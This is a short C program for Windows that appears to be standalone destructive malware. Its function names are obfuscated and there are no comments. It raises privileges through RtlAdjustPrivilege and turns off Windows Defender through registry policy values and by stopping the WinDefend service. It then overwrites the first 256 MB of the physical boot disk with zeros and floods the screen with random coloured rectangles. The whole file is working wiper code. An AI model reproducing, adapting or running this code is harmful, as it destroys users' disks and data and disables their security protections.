#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "gdi32.lib")

typedef NTSTATUS (NTAPI *pRtlAdjustPrivilege)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);

static void jS8f2(void) {
    HDC x = GetDC(NULL);
    if (!x) return;
    int a = GetSystemMetrics(SM_CXSCREEN), b = GetSystemMetrics(SM_CYSCREEN);
    srand(GetTickCount());
    for (int i = 0; i < 500; i++) {
        HBRUSH k = CreateSolidBrush(RGB(rand() % 256, rand() % 256, rand() % 256));
        RECT q; q.left = rand() % a; q.top = rand() % b;
        q.right = q.left + (rand() % 500) + 100; q.bottom = q.top + (rand() % 500) + 100;
        FillRect(x, &q, k); DeleteObject(k);
    }
    ReleaseDC(NULL, x);
}

static void dW9q4(void) {
    HANDLE v = CreateFileA("\\\\.\\PhysicalDrive0", GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (v == INVALID_HANDLE_VALUE) return;
    DWORD z; DeviceIoControl(v, FSCTL_LOCK_VOLUME, NULL, 0, NULL, 0, &z, NULL);
    DeviceIoControl(v, FSCTL_DISMOUNT_VOLUME, NULL, 0, NULL, 0, &z, NULL);
    uint8_t *m = (uint8_t *)calloc(1048576, 1);
    if (m) {
        for (int i = 0; i < 256; i++) {
            SetFilePointer(v, i * 1048576, NULL, FILE_BEGIN);
            WriteFile(v, m, 1048576, &z, NULL);
        }
        free(m);
    }
    CloseHandle(v);
}

static void pX3m1(void) {
    HKEY r;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Policies\\Microsoft\\Windows Defender", 0, KEY_SET_VALUE, &r) == ERROR_SUCCESS) {
        DWORD f = 1;
        RegSetValueExA(r, "DisableAntiSpyware", 0, REG_DWORD, (const BYTE*)&f, sizeof(f));
        RegSetValueExA(r, "DisableRealtimeMonitoring", 0, REG_DWORD, (const BYTE*)&f, sizeof(f));
        RegSetValueExA(r, "DisableBehaviorMonitoring", 0, REG_DWORD, (const BYTE*)&f, sizeof(f));
        RegSetValueExA(r, "DisableIOAVProtection", 0, REG_DWORD, (const BYTE*)&f, sizeof(f));
        RegCloseKey(r);
    }

    SC_HANDLE sc = OpenSCManagerA(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (sc) {
        SC_HANDLE svc = OpenServiceA(sc, "WinDefend", SERVICE_STOP | SERVICE_CHANGE_CONFIG);
        if (svc) {
            SERVICE_STATUS ss;
            ControlService(svc, SERVICE_CONTROL_STOP, &ss);
            ChangeServiceConfigA(svc, SERVICE_NO_CHANGE, SERVICE_DISABLED, SERVICE_NO_CHANGE, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
            CloseServiceHandle(svc);
        }
        CloseServiceHandle(sc);
    }
}

static void cT7k5(void) {
    HMODULE n = GetModuleHandleA("ntdll.dll");
    if (n) {
        pRtlAdjustPrivilege p = (pRtlAdjustPrivilege)GetProcAddress(n, "RtlAdjustPrivilege");
        if (p) {
            BOOLEAN b;
            p(20, TRUE, FALSE, &b);
            p(19, TRUE, FALSE, &b);
            p(17, TRUE, FALSE, &b);
        }
    }
}

int main(void) {
    cT7k5();
    pX3m1();
    dW9q4();
    jS8f2();
    return 0;
}